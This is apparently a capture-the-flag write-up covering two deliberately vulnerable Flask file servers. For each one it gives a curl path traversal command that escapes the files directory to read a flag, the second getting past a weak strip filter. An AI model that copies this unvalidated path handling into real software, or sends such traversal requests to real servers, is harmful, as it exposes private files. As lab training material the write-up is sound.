```
#!/usr/bin/exec-suid -- /usr/bin/python3 -I

import flask
import os

app = flask.Flask(__name__)


@app.route("/package", methods=["GET"])
@app.route("/package/<path:path>", methods=["GET"])
def challenge(path="index.html"):
    requested_path = app.root_path + "/files/" + path
    print(f"DEBUG: {requested_path=}")
    try:
        return open(requested_path).read()
    except PermissionError:
        flask.abort(403, requested_path)
    except FileNotFoundError:
        flask.abort(404, f"No {requested_path} from directory {os.getcwd()}")
    except Exception as e:
        flask.abort(500, requested_path + ":" + str(e))


app.secret_key = os.urandom(8)
app.config["SERVER_NAME"] = f"challenge.localhost:80"
app.run("challenge.localhost", 80)
```

here we can clearly see that there is no input validation i can just `/../..` and return to the root directory of the server : `curl --path-as-is "http://challenge.localhost:80/package/../../flag"`

---

```
#!/usr/bin/exec-suid -- /usr/bin/python3 -I

import flask
import os

app = flask.Flask(__name__)


@app.route("/items", methods=["GET"])
@app.route("/items/<path:path>", methods=["GET"])
def challenge(path="index.html"):
    requested_path = app.root_path + "/files/" + path.strip("/.")
    print(f"DEBUG: {requested_path=}")
    try:
        return open(requested_path).read()
    except PermissionError:
        flask.abort(403, requested_path)
    except FileNotFoundError:
        flask.abort(404, f"No {requested_path} from directory {os.getcwd()}")
    except Exception as e:
        flask.abort(500, requested_path + ":" + str(e))


app.secret_key = os.urandom(8)
app.config["SERVER_NAME"] = f"challenge.localhost:80"
app.run("challenge.localhost", 80)
```

in this example the server prevent beginning with the `/.` as it strips whats after completely we can however enter another directory then do the `/../..` : `curl --path-as-is "http://challenge.localhost:80/items/fortunes/../../../flag"`
